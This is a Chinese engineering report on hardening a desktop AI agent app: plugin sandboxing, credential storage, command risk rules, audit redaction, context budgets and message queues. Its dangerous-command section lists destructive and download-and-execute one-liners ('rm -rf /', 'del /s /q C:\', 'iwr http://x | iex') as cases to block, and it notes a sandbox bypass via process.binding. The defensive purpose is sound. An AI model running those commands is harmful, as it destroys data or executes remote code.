# Wexora 吸收 FastPlan 能力清单

> 调研日期：2026-12-22
> 调研对象：`D:/fastplan_new`（Rust 内核 + Rust 管理端 + Rust 网关 + Vue 前端）
> 对照对象：`D:/Wexora`（Electron + React 18 + Node/TS 本地后端）
> 方法：6 个只读子代理并行探测 —— 内核运行时 / 工具与沙箱 / 管理端 / 前端 / 工程化与文档 / Wexora 自身盘点。
> 口径：**只列 Wexora 没有、或明显更浅的能力**。Wexora 已实现的（技能 `allowed-tools`、计划审批、MCP、插件市场、worktree、终端、浏览器/CDP、Office 预览、审计/备份/用量）不重复列。

---

## P0 实施状态（2026-12-22）

P0 五项已全部落地，验证脚本：`npm run p0:verify`（29 项）+ `node server/scripts/verify.mjs`（55 项）。

| 项 | 状态 | 落地位置 | 说明 |
|---|---|---|---|
| P0-1 插件执行隔离 | ✅ 子进程 + 能力声明 + 护栏 | `server/src/sandbox/{PluginSandboxHost,host,preload,capabilities}.ts` | `worker_threads` → `child_process.fork`；`wexora.capabilities` 声明 fs/net/childProcess/worker/addons；preload 按能力拦 fs/net/子进程/worker/原生插件；子进程环境变量白名单；卸载 `taskkill /T` 杀进程树 |
| P0-2 凭据密钥下沉 | ✅ DPAPI CurrentUser | `server/src/services/keyring.ts` | 主密钥用 DPAPI 加密后落盘，与密文分离；旧 `.credential-key` 自动升级并删除；DPAPI 不可用时回落并告警 |
| P0-3 危险命令分类 | ✅ 规则扩充 + 编码解码 | `server/src/services/toolPermissions.ts` | 新增 18 条高危 / 8 条中危规则；解 PowerShell `-EncodedCommand` 后再判；审批详情带 `matched` / `decoded` |
| P0-4 审计脱敏 | ✅ 字段级脱敏 + 告警去重 | `server/src/services/audit.ts` | 路径/URL/IP/用户名加盐 SHA-256；token/secret/Authorization 直接 `[redacted]`；告警同 type 5 分钟去重 |
| P0-5 信任层级 | ✅ local / server / auto | `server/src/services/trustPolicy.ts`、`methods.ts`、`toolPermissions.ts` | server 硬上限 `workspace-write`、禁 shell / 工具联网、写执行联网逐次审批；`trust.get` / `trust.set` RPC；`session.accessMode.set` 自动夹取 |

**已知边界（写清楚，不粉饰）**

1. preload 护栏是**纵深防御**，不是硬边界。Node 的 `process.binding` 等内部入口仍可绕过；真正的硬边界是「凭据密钥不在磁盘上」（P0-2）+ 独立进程 + 最小环境变量。
2. **OS 级沙箱（AppContainer / restricted token / Job Object）未做**，预估 5–8 人日，属于 P0-1 的后半段。当前子进程隔离已经能挡住「插件崩溃带垮主进程」和「插件直接读凭据文件」，但挡不住「插件用 `process.binding` 绕过 fs 护栏后读任意文件」——后者需要原生侧配合。
3. 旧插件（`permissions: ['*']`，无 `capabilities`）按兼容能力运行：可读插件/数据/工作区、可联网，但**不能起子进程 / worker / 原生插件**。需要这些能力的旧插件必须补声明。

---

## P1 实施状态（2026-12-22）

P1 九项的后端能力已全部落地，验证脚本：`npm run p1:verify`（35 项）+ `node server/scripts/verify.mjs`（57 项）。

| 项 | 状态 | 落地位置 | 说明 |
|---|---|---|---|
| P1-1 上下文预算 | ✅ | `server/src/services/contextBudget.ts`、`sessions.ts` | token 估算（CJK 1/字、其余 4 字符/token）+ 分项构成 + 压缩线 80% + 三档；`session.contextUsage` RPC；历史按模型 `contextWindow` 收预算，不再只按字符 |
| P1-2 自动压缩 | ✅ | `sessions.ts` 的 `compact()` | `session.compact` RPC；压缩前自动打检查点；摘要落 `historySummary`，清空 `llmMessages`；`session/compact` 事件 |
| P1-3 上下文部分清理 | ✅ | `sessions.ts` 的 `contextExclude/Include/Clear/Undo` | `contextExcludedTurns` 只影响发给模型的历史，聊天记录 / 事件流原样保留；10 分钟内可撤销；`session/context-excluded` 等事件 |
| P1-4 任务 Token 预算 | ✅ | `server/src/services/goals.ts` | `GoalSnapshot.tokenBudget` / `tokensUsed`；`goal.setBudget` / `goal.addTokens` RPC；超预算转 `budget-limited`，提高预算后自动回 `active` |
| P1-5 消息排队 | ✅ | `server/src/services/sessionQueue.ts`、`sessions.ts` | 运行中提交走「下一轮排队」；持久化 `session_queue.json`；`session.enqueue` / `queue.list/update/remove/reorder/resume` RPC；停止 / 失败暂停派发 |
| P1-6 stopped 终态 | ✅ | `sessions.ts`、`plans.ts` 的 `markStopped()` | 回合成功但计划未完成 → `state='stopped'` + `plan/stop` 事件；`session.continue` 只续未完成步骤 |
| P1-7 提示词分层 | ✅ | `server/src/services/promptLayers.ts`、`sessions.ts` | `WEXORA.md` / `AGENTS.md` 槽位解析（Contract / Guidance / Hook / Identity）；项目内容默认 user 通道，`prompt-trust.projectChannel='developer'` 才进 system；`session.setNote` |
| P1-8 子智能体能力交集 | ✅ | `server/src/services/subagentCaps.ts`、`subagents.ts`、`index.ts` | 工具取交、轮次取小、写范围取严、沙箱取严；`task` 工具按父能力 ∩ 模板声明；`maxTurns` 落到子会话循环 |
| P1-9 首问预算收缩 | ✅ | `server/src/services/promptBudget.ts`、`sessions.ts` | 首轮技能 / 工具清单收缩到 top 3，降低首字延迟 |

**已知边界（写清楚，不粉饰）**

1. **UI 面还没做**：占用环、压缩按钮、清理面板、排队托盘、停止条都需要前端组件；后端 + RPC 已就绪，前端是下一步。
2. **`writeScope` 只落库，未在文件工具里强制**：子会话会带上写范围，但 `write_file` / `edit_file` 还没有按它校验；这是 P1-8 的后半段。
3. **压缩摘要的质量取决于 `summarize` 实现**：当前 `index.ts` 的 `summarize` 是 300 字中文摘要；长会话可能需要更细的分层摘要。
4. **队列的「立即补充当前任务」语义没做**：当前只做「下一轮排队」，与 FastPlan 的 P1 范围一致。

---

## P2 实施状态（2026-12-22）

P2 九项的后端能力已全部落地，验证脚本：`npm run p2:verify`（32 项）+ `node server/scripts/verify.mjs`（57 项）。

| 项 | 状态 | 落地位置 | 说明 |
|---|---|---|---|
| P2-1 计划确认闸门 | ✅ | `server/src/services/plans.ts`、`methods/agentExtras.ts` | `PlanItem` 增加 `phase` / `priority` / `nodeType` / `metadata`；`plan.dag` 返回节点 + 依赖边 + 阶段；`human-checkpoint` 节点 + `plan.checkpoint` / `plan.answerCheckpoint` |
| P2-2 提示词库 | ✅ | `server/src/services/promptLibrary.ts` | 不可变版本 + 内容哈希 + 发布 / 归档 / 回滚 / diff；每次变更写审计；`promptLibrary.*` RPC |
| P2-3 记忆中心 | ✅ | `server/src/services/memory.ts` | `confidence` / `originSessionId` / `originMessageId`；`memory.stats` / `merge` / `split` / `promote` / `audit`；变更审计落盘 |
| P2-4 Agent Studio | ✅ | `server/src/services/agent-presets.ts` | 发布状态机（draft / pending / published / archived）+ 版本历史；`agentPreset.publish` / `archive` / `rollback` / `export` / `import` |
| P2-5 调用链火焰图 | ✅ | `server/src/services/sessions.ts` 的 `traceTree()` | 扁平事件流折叠成 turn → step → tool 树；未闭合区间不填 0；`session.traceTree` RPC |
| P2-6 技能商店 + 合并 | ✅ | `server/src/services/skills.ts`、`skillMarket.ts` | 市场条目带 `version`；安装时记 `installedInstruction` / `contentHash`；`threeWayMerge` 行级三方合并；`skill.checkUpdates` / `merge` / `rollback` |
| P2-7 任务中心 | ✅ | `server/src/services/taskCenter.ts`、`sessions.ts` | 跨类型统一视图 + 游标分页 + CAS 取消；会话回合自动登记；`taskCenter.list` / `get` / `cancel` / `prune` |
| P2-8 错误单一真源 | ✅ | `server/src/services/errorKinds.ts` | `code → { title, owner, action }` 映射表；`error.describe` / `error.list` RPC；未知 code 回落 |
| P2-9 慢回合诊断 | ✅ | `server/src/services/sessions.ts` | `turnTiming = { modelMs, toolMs, totalMs, steps }`；`session.turnTiming` RPC |

**已知边界（写清楚，不粉饰）**

1. **UI 面还没做**：计划 DAG 视图、提示词库管理页、记忆中心、Agent Studio、火焰图、任务中心、错误卡片都需要前端组件；后端 + RPC 已就绪。
2. **任务中心只接了会话回合**：工作流 / 作业 / 子智能体 / 定时任务还没登记；`TaskCenter.upsert` 已就绪，接线是下一步。
3. **技能三方合并是行级实现**，不是完整 diff3；冲突时保留双方内容 + 标记，交给用户手选。
4. **提示词库是独立存储**：会话还没有「绑定某个已发布 pack」的字段；`promptLibrary.*` 已能管理版本，绑定是下一步。
5. **`writeScope` 仍未在文件工具里强制**（P1-8 的后半段）。

---

## P3 实施状态（2026-12-22）

P3 六项已全部落地，验证脚本：`npm run p3:verify`（18 项，含门禁 + E2E）+ `npm run check`。

| 项 | 状态 | 落地位置 | 说明 |
|---|---|---|---|
| P3-1 自动更新 | ✅ | `server/src/services/updater.ts` | 版本比较 / manifest 检查 / 流式下载 + SHA-256 校验 + 断点续传 / 暂存 journal / 回滚；`update.check` / `download` / `stage` / `apply` / `rollback` / `status` RPC；`host.updateInfo` 返回真实数据 |
| P3-2 资源更新体系 | ✅ | `server/src/services/resourceRegistry.ts` | 技能 / MCP / 插件 / 模板 / 工具统一回执（版本 / 哈希 / 来源 / 安装时间 / 备份路径）；`resource.list` / `get` / `record` / `rollback` / `remove` / `prune` RPC |
| P3-3 门禁 | ✅ | `scripts/check-layer-boundary.mjs`、`check-protocol-compat.mjs`、`check-closure.mjs`、`.githooks/pre-commit` | 分层边界（server ↛ 前端、前端 ↛ server、shell ↛ server）；RPC 重复 / 命名 / 基线；依赖闭包（裸模块必须在根 package.json）；`npm run check` 四道全跑 |
| P3-4 E2E 验收矩阵 | ✅ | `e2e/run.mjs` | 独立数据目录起服务端；8 个编号用例（启动 / 会话 / 设置 / 审计 / 任务中心 / 错误口径 / 启动归因）；`e2e/gate.json`；退出码 0/1/2（PASS/FAIL/BLOCKED） |
| P3-5 发布包自检 | ✅ | `scripts/verify-dist.mjs` | 根目录白名单；禁止项（.env / *.pem / credentials.json / audit.jsonl …）；密钥扫描（只报文件名）；版本一致；`--smoke` 真启动冒烟 |
| P3-6 启动性能归因 | ✅ | `server/src/services/startupProfile.ts`、`index.ts` | 6 个锚点（server:start / settings:loaded / llm:ready / sessions:loaded / plugins:loaded / server:listening）；慢段标记；`host.startupProfile` RPC |

**已知边界（写清楚，不粉饰）**

1. **`update.apply` 只写 journal**：真正替换 exe 需要壳侧配合（Electron 主进程 / 安装器）；服务端负责检查 / 下载 / 校验 / 暂存 / 回滚。
2. **资源回执是台账，还没接到安装路径**：插件市场 / 技能服务安装时还没有自动 `resource.record`；`resource.*` RPC 已就绪，接线是下一步。
3. **E2E 用例是冒烟级**：8 个用例覆盖启动与主链路，工具循环 / 插件安装 / 备份恢复 / 更新还没进矩阵。
4. **`verify-dist` 的白名单基于当前 Electron 布局**：换 Electron 版本 / 打包配置时要同步。
5. **启动归因只测服务端**：Electron 壳的阶段（窗口创建 / 首屏）由 `shell/src/main.ts` 单独打日志，还没汇总到同一个 profile。

---

## 接线与 OS 沙箱（2026-12-22）

### 接线（后端能力 → 实际路径）

| 项 | 状态 | 落地位置 | 说明 |
|---|---|---|---|
| **writeScope** | ✅ | `server/src/tools/registry.ts`、`sessions.ts`、`index.ts` | 新增 `TOOL_WRITE_SCOPE` ALS；`write_file` / `edit_file` 在 `resolveWithin` 之后校验写目标是否落在允许目录内，越界抛 `WRITE_OUT_OF_SCOPE`；`runWithWriteScope` 由 `tools.run` 按会话写入 |
| **任务中心** | ✅ | `workflows.ts`、`jobs.ts`、`scheduler.ts`、`subagents.ts`、`sessions.ts` | 工作流运行 / 作业 / 定时任务 / 子智能体 / 会话回合全部登记；`setTaskCenter` 注入 |
| **资源回执** | ✅ | `pluginMarket.ts`、`skills.ts` | 插件安装 / 卸载、技能创建 / 更新 / 删除自动 `resource.record` / `remove` |
| **提示词库绑定** | ✅ | `sessions.ts`、`methods.ts`、`index.ts` | `session.bindPromptPack`；绑定后 `system` 层替换预设、`project` 层走 developer、`session` 层进 user 通道；只有 `published` 包的 `currentVersion` 生效 |

### OS 沙箱（P0-1 后半段）

- 新增 `shell/sandbox-helper/`（Rust + `windows-sys`）：`wexora-sandbox.exe` 用 **Job Object**（`KILL_ON_JOB_CLOSE` + `SILENT_BREAKAWAY_OK`）包住插件子进程，关掉作业杀整棵进程树。
- `PluginSandboxHost` 增加 `osSandbox` 模式：`WEXORA_OS_SANDBOX=1` 时用辅助进程 + **stdio JSON-lines** 协议（`host.ts` 新增 `stdioPort()`），辅助进程缺失时自动回退普通 `fork`。
- `build:sandbox` 脚本 + `extraResources` 打包 `resources/sandbox/wexora-sandbox.exe`。
- **为什么不是受限令牌 / 低完整性**：`CreateProcessAsUser` / `CreateProcessWithTokenW` 需要 `SeAssignPrimaryTokenPrivilege` / `SeImpersonatePrivilege`，标准用户没有；桌面应用不能要求管理员权限。Job Object 是标准用户能拿到的最强 OS 级约束，fs / net 仍由 preload 护栏负责。

### E2E 扩矩阵

`e2e/run.mjs` 从 8 个用例扩到 **12 个**：E01–E08 基础链路、E09 工具循环（`WEXORA_E2E_MOCK=1` 的 mock executor 先调 `read_file` 再收尾）、E10 会话导出与检索、E11 备份、E12 更新状态（编号 E01–E12 连续无缺口，由 `check-docs.mjs` 校验）。

### 验证

```
npm run wiring:verify    9/9
npm run p0:verify        9/9
npm run p1:verify       35/35
npm run p2:verify       32/32
npm run p3:verify       20/20（含 OS 沙箱）
node e2e/run.mjs        12/12
npm run check           三道门禁全过（399 个 RPC 方法）
npm run build           全绿
```

### 已知边界

1. **OS 沙箱是 Job Object，不是受限令牌**：标准用户拿不到 `SeImpersonatePrivilege`，所以做不到低完整性 / 受限令牌；fs / net 仍靠 preload 护栏（`process.binding` 可绕过）。
2. **`writeScope` 不覆盖 `run_command`**：shell 可以写任意路径；要覆盖需要命令级沙箱，属于后续。
3. **MCP 资源回执还没接**：`resource.record` 已就绪，MCP 安装 / 更新路径还没调用。
4. **E2E 还没覆盖备份恢复 / 更新下载**：E11 只验证备份创建 + 列表，E12 只验证状态。

---

## MCP 与技能增强（2026-12-22）

### MCP

| 项 | 落地位置 | 说明 |
|---|---|---|
| **服务端通知** | `mcp/client.ts`、`services/mcp.ts` | `notifications/tools/list_changed` 立即重拉工具面；`resources/list_changed` / `prompts/list_changed` 记审计。stdio 与 HTTP 都处理（HTTP 的 SSE 帧逐条派发） |
| **工具结果归一化** | `tools/registry.ts` 的 `normalizeMcpResult` | `content` 数组拼成正文；image / resource 给可读标记；`structuredContent` 兜底；`isError` 透传成工具级错误 |
| **按工具超时** | `services/mcp.ts` 的 `callTool(..., timeout)` | 缺省 30s，可按工具调大 |
| **resource templates** | `mcp/client.ts` 的 `listResourceTemplates` | `resources/templates/list` + `mcp.resourceTemplates` RPC |
| **分页** | `mcp/client.ts` | `resources/list` / `prompts/list` 支持 `nextCursor`（最多 50 页） |
| **OAuth2 刷新** | `services/mcp.ts` | 401 / invalid_token 时清 token 缓存 + 重建会话重试一次 |
| **健康检查并发** | `services/mcp.ts` 的 `health()` | 从串行改 `Promise.all` |

### 技能

| 项 | 落地位置 | 说明 |
|---|---|---|
| **frontmatter 元数据** | `services/skills.ts` 的 `parseSkillMarkdown` | 支持 `license` / `author` / `homepage` / 嵌套 `metadata`（缩进 map） |
| **搜索 / 过滤** | `skill.search` RPC | 名称 / 描述 / 标签 / 分类 / 备注；支持 category / tag / source / enabled 过滤 |
| **启停** | `skill.setEnabled` RPC | 停用后不再命中 / 注入 |
| **复制** | `skill.duplicate` RPC | 新 id / 新名字，命中计数归零 |
| **导出** | `skill.export` RPC | 生成 `SKILL.md`（含 frontmatter） |
| **校验** | `skill.validate` RPC | 不写盘，返回 errors / parsed |
| **依赖检查** | `skill.validateDependencies` RPC | 列出缺失的技能 |
| **permissions → 工具面** | `allowedToolsFor` | `permissions`（fs / net / shell / mcp）展开成工具名，与 `allowed_tools` 取交集 |

### 验证

```
npm run mcp-skills:verify   18/18
npm run p0:verify            9/9
npm run p1:verify           35/35
npm run p2:verify           32/32
npm run p3:verify           20/20
npm run wiring:verify        9/9
node e2e/run.mjs            12/12
node server/scripts/verify.mjs  65/65
npm run check               三道门禁全过（406 个 RPC 方法）
npm run build               全绿
```

### 已知边界

1. **HTTP GET SSE 流没实现**：Streamable HTTP 服务端通过 GET 推的服务端请求（sampling / roots）收不到；POST 响应里的通知已处理。
2. **`sampling/createMessage` 仍不支持**：需要把 LLM executor 接进 MCP 会话，属于后续。
3. **`notifications/cancelled` 没发**：工具取消只断言 Promise，没通知服务端。
4. **`progress` token 没发**：长工具没有进度帧。
5. **`elicitation/create` 没实现**：新版 MCP 的人机交互请求。
6. **技能 `permissions` 映射较粗**：`mcp` 类别没有展开成 `mcp__*` 工具（需要动态展开）。

---

## 0. 一句话结论

**Wexora 的能力面已经比 FastPlan 宽，差距在深度。**

FastPlan 的功能数量远少于 Wexora（它没有 OCR、TTS、图像生成、电脑操作、浏览器自动化；Office 文档生成它有，但走的是 jmisdoc 工具链，不是通用预览/编辑），但它把几件事做成了**有契约、有状态机、有 UI、有审计的闭环**：

1. **上下文预算**：占用环 + 分项构成 + 压缩线 + 按轮次清理 + 任务 Token 预算。
2. **提示词治理**：L0–L3 分层 + 槽位文件 + 信任分级 + 版本 + 审计 + 自进化。
3. **计划续跑**：计划确认闸门 + `stopped` 终态 + 只续未完成步骤 + 消息排队。
4. **资源版本化**：技能/MCP/模板/工具统一「上架→检查→安装→回执→回滚→卸载」。
5. **交付与门禁**：自动更新 + 协议兼容 diff + 分层边界 + E2E 验收矩阵 + 发布包自检。

Wexora 在这些位置大多是**单函数、空壳或纯 UI**。下面按优先级展开。

---

## 1. 优先级判定标准

| 级别 | 判据 | 不做会怎样 |
|---|---|---|
| **P0** | 安全 / 正确性，可被本地恶意插件或误操作直接击穿 | 凭据泄露、任意命令执行、审计不可信 |
| **P1** | 智能体主循环质量，决定日常好不好用 | 长会话必崩、上下文失控、任务跑不完 |
| **P2** | 产品化，决定能不能长期用 | 能力有了但用户找不到、管不了、信不过 |
| **P3** | 工程化与交付，决定演进速度 | 每次发版靠手、回归靠人、更新靠重装 |

---

## 2. P0 —— 信任与安全基线

### P0-1 插件执行隔离：从 worker_threads 到能力声明 + 子进程/OS 沙箱

**现状（Wexora）**
`server/src/sandbox/PluginSandboxHost.ts:38-50` 每个沙箱插件起一个 `worker_threads` Worker，只设了 `resourceLimits`（内存上限）。Worker 与主进程**同用户、同文件系统、同网络**，能读 `credentials.json`、能 `child_process`、能访问任意端口。插件来源是 npm / GitHub / 任意 URL（`server/src/services/pluginMarket.ts`），等于把本机完全交给一个下载下来的包。

**FastPlan 做法**
- `fastplan-rs/plugin/src/manifest.rs:7`：`PluginManifest` 声明式捆绑 `skills / mcp_servers / apps / hooks / interface`，能力是**清单的一部分**，不是运行时猜测。
- `fastplan-rs/windows-sandbox-rs/src/cap.rs:15`、`token.rs:25`、`process.rs:75`：随机 capability SID + `CreateRestrictedToken` + Job Object，把「工作区可写/只读」做成令牌级能力。
- `fastplan-rs/secrets/src/local.rs:30`：密钥用 age 加密，口令存系统钥匙串，**不进子进程环境变量**。

**吸收形态**
1. 插件 manifest 增加 `capabilities: { tools[], http[], events[], services[], fs: 'none'|'workspace'|'all', net: 'none'|'loopback'|'any' }`。
2. 执行从 `worker_threads` 换成 `child_process.fork` + 显式 env 白名单（不继承 `process.env` 全量）+ cwd 限定 + 无网络或仅回环。
3. Windows 上进一步用 Job Object 限制子进程树，用受限令牌/AppContainer 限制文件系统（可参考 `wsb-cmd` 的「原生侧执行、TS 侧编排」分工）。
4. 未声明的能力在运行时**硬失败**，不是静默降级。

**验收**
- 声明 `net: 'none'` 的插件 `fetch` 失败。
- 未声明 `fs` 的插件读不到 `credentials.json`。
- 插件崩溃/死循环不影响主进程，内存超限被杀。

**成本**：子进程化 3–5 人日；OS 沙箱再加 5–8 人日。

---

### P0-2 凭据密钥下沉到系统钥匙串

**现状（Wexora）**
`server/src/services/credentials.ts:27-52` 已经用 AES-256-GCM 加密，但密钥写在 `ensureDataDir()/.credential-key`，**和密文同目录**。对本地攻击者或恶意插件来说，这等同于明文。

**FastPlan 做法**
`fastplan-rs/secrets/src/local.rs:30` 用 age 加密文件；`fastplan-rs/keyring-store/src/lib.rs:29` 把口令放进系统钥匙串（Windows 凭据管理器 / macOS Keychain）。密钥与密文**不同处**。

**吸收形态**
- 主路径：Windows 凭据管理器（`CredWrite`/`CredRead`，可用 `windows-credential-manager` 或 PowerShell `cmdkey` 封装）。
- 降级路径：DPAPI（`CryptProtectData`，绑定当前用户），密钥不落盘。
- 迁移：启动时检测旧 `.credential-key`，解密后用新后端重写，再删除旧文件。
- 环境变量来源的凭据**不落盘**（当前会写进 `credentials.json`）。

**验收**
- 删除 `.credential-key` 后凭据不可解密。
- 凭据管理器里能看到 Wexora 条目，文件里只有密文。
- 旧版本升级后无需用户重新输入密钥。

**成本**：2–3 人日。

---

### P0-3 危险命令语义分类 + 规则化执行策略

**现状（Wexora）**
`server/src/services/toolPermissions.ts` 的审批是**按工具名**的：批准一次 `run_command`，该会话内任意命令都放行。没有命令内容分析。

**FastPlan 做法**
- `fastplan-rs/shell-command/src/command_safety/is_dangerous_command.rs:36`、`windows_dangerous_commands.rs:6`、`powershell_tree_sitter.rs`：对 cmd / PowerShell / bash 分别做结构化解析，识别 `rm -rf`、`del /s`、`Invoke-WebRequest | iex`、下载执行等。
- `fastplan-rs/execpolicy/src/rule.rs:96`：`prefix_rule` / `host_executable` / `network_rule` 声明式规则，allow / prompt / forbidden 三态，带自校验样例。

**吸收形态**
1. 在 `run_command` 执行前加 `classifyCommand(cmd, shell)`，返回 `{ dangerous, reasons[], matchedRule }`。
2. 审批弹窗显示解析结果（「将删除 C:/ 下所有文件」），而不是只显示命令原文。
3. 规则文件用 JSON 存 `prefix_rule` 子集，支持 `allow` / `ask` / `deny` 三态；默认 deny 高危前缀。
4. 审批粒度从「工具」下沉到「命令模式」：`git status` 可一次批准，`rm` 每次都问。

**验收**
- `rm -rf /`、`del /s /q C:\`、`iwr http://x | iex` 默认拒绝。
- `git status`、`ls` 直接放行，不弹审批。
- 规则文件语法错误时启动告警，不静默失效。

**成本**：3–4 人日。

---

### P0-4 审计脱敏 + 告警去重

**现状（Wexora）**
`server/src/services/audit.ts:37` 直接 `JSON.stringify(entry)` 落盘，路径、命令、URL、可能的密钥原文都在里面。

**FastPlan 做法**
`fastplan-gateway/crates/fp-gateway/src/audit.rs`：路径 / URL / IP / 用户名写盘前做**加盐 SHA-256**；`logging.rs` 行级脱敏 + 跨天轮转；`alert.rs` 同 kind 去重 + 滑动窗口阈值。

**吸收形态**
- 审计 entry 增加 `redact` 策略：`path` / `url` / `ip` / `user` 字段哈希，`secret` / `token` / `key` 字段直接 `[redacted]`。
- 导出时二次扫描，命中敏感模式则拒绝导出并提示。
- 告警（崩溃、审批绕过、插件安装）按 kind 去重，5 分钟窗口内只发一次。

**验收**
- 审计导出里搜不到明文路径与密钥。
- 同一类告警连续触发只产生一条记录。

**成本**：1–2 人日。

---

### P0-5 信任层级（local / server / auto）与策略合成

**现状（Wexora）**
只有一个全局 `accessMode` + 本机 RPC 令牌。但 `server/src/services/tunnel.ts`、`im.ts`、`pluginWebServer.ts` 都提供了外部可达面；`pluginWebServer` 的 host/port 由宿主回填，可被配置成非回环。

**FastPlan 做法**
`docs/本地与服务器调用策略分级-整体分析与开发指导-20261206.md`：
- `local`：本机桌面，策略放开且可配置。
- `server`：服务器前门，策略收紧且硬上限。
- `auto`：兼容回退，按部署属性推断，**推断结果必须启动校验**，不允许「配置漏写就自动变本地」。
- 关键判据：**回环地址不能作为「本地」的判据**，要看网关实例的部署属性。

**吸收形态**
- settings 增加 `trustTier: 'local' | 'server' | 'auto'`。
- 新增 `resolvePolicy(tier, requestedAccessMode)` 纯函数，返回实际权限、审批策略、网络策略。
- `server` 模式硬上限 `workspace-write` + 必须审批 + 禁止 `danger-full-access`。
- `auto` 推断为 server 时，启动日志打警告并在设置页显示。

**验收**
- server 模式下请求 `:danger-full-access` 被拒并返回明确错误码。
- auto 模式在非桌面部署下自动降级，设置页有提示。
- 策略是纯函数，可单测覆盖三种 tier × 三档 accessMode。

**成本**：2 人日。

---

## 3. P1 —— 智能体主循环质量

### P1-1 上下文预算与占用环

**现状（Wexora）**
- `server/src/llm/executor.ts:241-242` 已经要求上游回 `usage`，`usage.ts` 也按轮记录 token。
- 但 `server/src/services/sessions.ts:1825-1865` 的裁剪是**按字符**的固定阈值（80 条 / 单条 20K / 总量 120K），**不读模型的 `contextWindow`**（`llm/catalog.ts:12` 有该字段，没人用）。
- 前端 dsh trajectory 能看单轮 token，但没有「当前上下文占窗口多少」的概念。

**FastPlan 做法**
- `fastplan-rs/overlay/crates/context-ring/src/lib.rs`：环配置与三档阈值。
- `fastplan-rs/history/src/prompt_stats.rs`、`core/src/context_usage.rs`：分项统计（系统指令 / 工具说明 / 对话历史 / 附件 / 工具输出）。
- `fastplan-rs/app-server-protocol/src/protocol/common.rs:746`：`thread/contextUsage` 协议。
- `docs/上下文占用环与任务Token预算规范-20261127.md`：三档（正常 <50% 且 <200K；偏长 ≥50% 或 ≥200K；将满 ≥80% 或 ≥500K）、只升不抖、上限未知不画环、悬停/单击/双击三操作。

**吸收形态**
1. 新增 `estimateTokens(messages, model)`：优先用模型 tokenizer，退化为「字符/4 + 工具 schema 估算」，标记 `estimated`。
2. 每次请求前产出 `contextUsage: { usedTokens, compactAt, window, estimated, breakdown[] }`，落进 session 记录并暴露 RPC。
3. 前端在 composer 上方画环：比例 = `100 - round(剩余/上限*100)`，上限优先取 `compactAt`。
4. 三档阈值做成配置，三端（桌面/Web/TUI 等价物）读同一份默认值。

**验收**
- 环的比例与上游返回的 `prompt_tokens` 偏差 < 10%。
- 上限未知时只显示「已用 88K」，不猜百分比。
- 档位在压缩/清理/切模型后允许下降，估算小幅回落不降档。

**成本**：4–6 人日。

---

### P1-2 自动压缩（compact_at + 可解释 + 可回滚）

**现状（Wexora）**
`sessions.ts:1275-1286` 有一个 `summarize` 钩子，能在裁剪时生成 `historySummary`，但**没有触发条件**：不按 `contextWindow`、没有 `compact_at`、用户无法主动压缩、压缩后无法回滚。

**FastPlan 做法**
- `fastplan-rs/history/src/compaction_checkpoint.rs`：压缩前打检查点。
- `fastplan-rs/core/src/session/context_window.rs:12`：窗口与压缩线计算。
- 协议 `thread/compact/start`：用户主动压缩。
- 规范文档 §4.2：压缩后仍显示「模型窗口 / 压缩线 / 已用」，并说明「细节可能丢失」。

**吸收形态**
1. 按 `contextWindow × compactAt`（默认 0.8）自动触发；触发前打 checkpoint。
2. 摘要保留：系统指令、会话目标、最近 N 轮、被压缩内容的 ≤200 字摘要。
3. 压缩事件进 trajectory，标注「Between turns」；提供「立即压缩」按钮。
4. 压缩后可从 checkpoint 回滚。

**验收**
- 长会话自动压缩后仍能续跑，且不重复注入已摘要内容。
- 压缩前 checkpoint 可回滚到压缩前状态。
- 摘要里不包含被清除轮次的原文。

**成本**：3–5 人日。

---

### P1-3 上下文部分清理（非破坏 + 撤销）

**现状（Wexora）**
`sessions.ts:1049-1061` 的 `rollbackToMessage` 是**破坏性截断**：`record.events = kept`、`record.messages = slice(0, surfaceCount)`，聊天记录直接消失，没有「保留显示但移出上下文」的语义。

**FastPlan 做法**
`docs/PRD-上下文圆环清理菜单-20261213.md`：
- 按轮次勾选，**默认全选（勾 = 清除）**，取消勾选 = 保留。
- 被清除的轮次在聊天区**仍然显示**，左侧灰标记「未在上下文中」。
- 下一次提问发出前可**撤销**；单条可「放回上下文」。
- 固定保留：系统指令、工具说明、会话目标、正在进行的一轮。
- 可选「为清除的内容留一句摘要」。

**吸收形态**
1. session 记录增加 `contextExcludedTurns: number[]`（存 seq），构建 `llmMessages` 时过滤，**不删数据**。
2. 新增 `session.contextExclude` / `contextInclude` / `contextClear` RPC。
3. 前端「清理上下文」面板：清单 + 实时汇总（将清除 8 轮 ≈ 52K，清理后 27K/128K）+ 撤销 toast。
4. 被排除轮次在聊天区灰标记，hover 显示「未在上下文中」。

**验收**
- 排除 8 轮后上下文下降，聊天记录完整。
- 撤销后上下文恢复。
- 刷新后排除状态持久。

**成本**：4 人日。

---

### P1-4 任务 Token 预算

**现状（Wexora）**
`server/src/services/goals.ts` 的 `GoalRecord` 没有 `tokenBudget` / `tokensUsed` 字段；目标只有 active / paused / completed。

**FastPlan 做法**
- `ThreadGoal{ tokenBudget, tokensUsed, status }`，缺省上限取配置 `[goals] max_goal_token_budget`。
- 预算用超后目标状态变「预算受限」并**暂停**，提供「提高预算并继续」。
- 规范文档 §4.2：显示「剩余预算约够 10 步」（剩余预算 ÷ 每步上下文消耗）。

**吸收形态**
1. `GoalRecord` 增加 `tokenBudget?: number`、`tokensUsed: number`、`status: 'active' | 'paused' | 'budget-limited' | 'completed'`。
2. 每轮结束把 `usage.total_tokens` 累加到 `tokensUsed`。
3. 超预算 → `status = 'budget-limited'`，停止派发，UI 显示「提高预算并继续」。
4. 预算上限可配置，防误设。

**验收**
- 预算 100K，用到 100K 后目标暂停。
- 提高预算后目标恢复，`tokensUsed` 不归零。
- 没有预算的目标只显示累计消耗，不猜百分比。

**成本**：2–3 人日。

---

### P1-5 单会话消息排队

**现状（Wexora）**
`server/src/methods.ts:595` 的 `session.updateQueue` 是空壳：`async () => ({ accepted: true })`。运行中发消息没有排队语义。

**FastPlan 做法**
`docs/FastPlan单会话消息排队与前端显示PRD-20261112.md`：
- **下一轮排队**：运行中允许提交，当前回合结束后按顺序逐条启动为独立回合。
- 排队消息**不进入当前模型上下文**。
- 持久化 + 刷新/断线恢复 + `request_id` 去重。
- 可编辑、可撤回、可拖动排序；停止/失败后**暂停派发**，需用户点「继续执行」。
- 前端托盘贴合输入框，不插入对话正文；只有 1 条时不显示序号。

**吸收形态**
1. 服务端 `session_queue.json`：`{ id, sessionId, requestId, content, attachments, model, status, createdAt, order }`。
2. RPC：`session.enqueue` / `session.queue.list` / `session.queue.update` / `session.queue.remove` / `session.queue.reorder` / `session.queue.resume`。
